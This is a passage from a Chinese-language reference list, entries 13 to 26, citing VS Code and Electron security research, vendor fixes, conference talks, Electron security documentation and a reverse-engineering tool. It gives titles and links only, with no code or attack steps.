- [13] [Visual Studio Code - 受限模式下的远程代码执行（CVE-2021-43908）](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [通过 VS Code Webview 键盘事件注入，一键窃取 GitHub Token](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code 问题 #319593：Webview 可以触发主工作区中的任意键盘快捷键](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705：确认是否打开笔记本，并停止接受调用方提供的 installExtension 上下文](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813：阻止在笔记本 Webview 中以编程方式重新分发按键和点击事件](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89／本地工作区扩展](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom：我是如何在两周内攻破所有主流 IDE 的](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt：在发现 Electron 新攻击面的同时攻破热门桌面应用](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron 安全](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow 的 webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA：逆向工程一切](https://github.com/morluto/rea)
- [24] [REA JavaScript 工件重建](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA 跨层 JavaScript 应用工作流程](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research：绕过 ChatGPT 锁定模式](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
